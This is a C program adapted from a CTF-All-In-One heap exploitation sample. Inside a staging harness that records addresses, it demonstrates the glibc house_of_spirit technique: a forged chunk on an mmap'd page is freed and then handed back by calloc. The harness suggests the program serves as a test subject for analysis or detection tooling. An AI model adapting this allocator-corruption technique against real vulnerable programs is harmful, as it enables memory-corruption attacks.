/* house_of_spirit, adapted from
 * CTF-All-In-One/src/others/3.1.6_heap_exploit/house_of_spirit.c
 * The fake chunk is placed on a private page instead of the stack. */
#include "staged.h"

int main(int argc, char **argv) {
    const char *out = argc > 1 ? argv[1] : "/tmp/staged_addrs.txt";
    staged_begin(out);

    void *chunks[7];
    for (int i = 0; i < 7; i++) chunks[i] = malloc(0x30);
    for (int i = 0; i < 7; i++) free(chunks[i]);

    long *fake = mmap(NULL, 1 << 12, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    fake[0] = 0;
    fake[1] = 0x40;       /* size of the fake chunk */
    fake[9] = 0x1234;     /* next chunk size */
    void *victim = &fake[2];

    staged_addr("chunk0", chunks[0]);
    staged_addr("target", victim);
    staged_addr("bin", (void *)main);
    staged_ready();

    if (argc > 2) staged_wait_go(argv[2]); else staged_wait_flush();
    fprintf(stderr, "trigger: free(fake)\n");
    free(victim);                       /* fake chunk enters fastbin */
    void *allocated = calloc(1, 0x30);  /* returns the fake chunk */
    ((unsigned long *)allocated)[0] = 0x4242424242424242UL;
    fprintf(stderr, "trigger done: %p\n", allocated);

    void *ptrs[] = {victim, chunks[0]};
    staged_use(ptrs, 2, 3);
    sleep(30);
    return 0;
}
